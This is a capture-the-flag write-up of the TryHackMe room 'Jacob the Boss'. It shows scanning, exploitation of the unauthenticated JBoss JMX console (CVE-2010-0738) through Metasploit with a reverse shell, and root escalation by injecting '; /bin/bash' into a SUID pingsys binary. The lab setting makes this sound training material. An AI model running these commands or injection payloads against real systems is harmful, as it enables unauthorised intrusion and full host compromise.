# TryHackMe - Jacob the Boss

* **Platform:** TryHackMe
* **Room:** Jacob the Boss
* **Difficulty:** Medium
* **Tools Used:** Nmap, Gobuster, Metasploit, JexBoss, Netcat, SSH

## TL;DR Summary

```text
Service Enumeration
        ↓
JBoss JMX Console Discovery
        ↓
CVE-2010-0738 Exploitation
        ↓
Shell as jacob
        ↓
SUID Enumeration
        ↓
pingsys Command Injection
        ↓
Root
```

## Enumeration

I added the room hostname to my hosts file and scanned all TCP ports.

```bash
export ip=10.10.10.10
echo "$ip jacobtheboss.box" | sudo tee -a /etc/hosts

nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE VERSION
22/tcp   open  ssh
80/tcp   open  http    Apache
3306/tcp open  mysql
8080/tcp open  http    JBoss
8083/tcp open  http
4445/tcp open  java-rmi
```

The web server on port 80 hosted a Dotclear blog. The JBoss service on port 8080 was more interesting.

```bash
gobuster dir -u http://jacobtheboss.box:8080 -w /usr/share/wordlists/dirb/common.txt

/jmx-console       (Status: 200)
/web-console       (Status: 200)
/invoker           (Status: 200)
```

The JBoss JMX console was accessible without authentication.

## Analysis

I ran the Nmap vulnerability scripts against the JBoss service.

```bash
nmap -Pn -p 8080 --script vuln $ip

8080/tcp open http
| http-vuln-cve2010-0738:
|   JBoss JMX Console authentication not required
|_  Vulnerable to CVE-2010-0738
```

CVE-2010-0738 allowed unauthenticated deployment through the JBoss management interface. I searched for the corresponding exploit.

```bash
searchsploit JBoss 2010-0738

JBoss JMX-Console - Authentication Bypass / Deployment
```

## Exploitation

### JBoss Remote Code Execution

I started Metasploit and loaded the JBoss deployment module.

```bash
msfconsole -q
search jboss_deploymentfilerepository

use exploit/multi/http/jboss_deploymentfilerepository
show options

set RHOSTS 10.10.10.10
set RPORT 8080
set LHOST 10.10.10.20
set LPORT 4444
exploit
```

Metasploit deployed a WAR payload and returned a reverse shell.

```bash
[*] Uploading deployment
[*] Executing payload
[*] Command shell session opened

whoami
jacob

id
uid=1001(jacob) gid=1001(jacob) groups=1001(jacob)
```

I read the user flag.

```bash
cat /home/jacob/user.txt
********************************
```

## Privilege Escalation

### SUID Enumeration

I searched for SUID binaries owned by root.

```bash
find / -type f -user root -perm -4000 2>/dev/null

/usr/bin/passwd
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/pingsys
/usr/bin/crontab
```

The custom `pingsys` binary was unusual, so I checked its properties and behaviour.

```bash
ls -l /usr/bin/pingsys
-rwsr-xr-x 1 root root 12K /usr/bin/pingsys

/usr/bin/pingsys 127.0.0.1

PING 127.0.0.1
4 packets transmitted, 4 received
```

The program passed the supplied value to a shell command. I tested whether a command separator was interpreted.

```bash
/usr/bin/pingsys "127.0.0.1; id"

PING 127.0.0.1
uid=0(root) gid=1001(jacob) groups=1001(jacob)
```

The SUID program executed the injected command as root. I appended a shell command.

```bash
/usr/bin/pingsys "127.0.0.1; /bin/bash"

[root@jacobtheboss ~]# whoami
root

[root@jacobtheboss ~]# id
uid=0(root) gid=1001(jacob) groups=1001(jacob)
```

Finally, I read the root flag.

```bash
cat /root/root.txt
********************************
```

## What We Learned

* Full port scans are important when a host exposes multiple management services.
* JBoss JMX consoles should never be exposed without authentication and network restrictions.
* CVE-2010-0738 can lead to remote code execution through an unauthenticated JBoss console.
* Custom SUID utilities need the same review as standard system binaries.
* Passing user input to `system()` or a shell without validation creates command injection.
* A SUID command-injection flaw provides direct root execution.
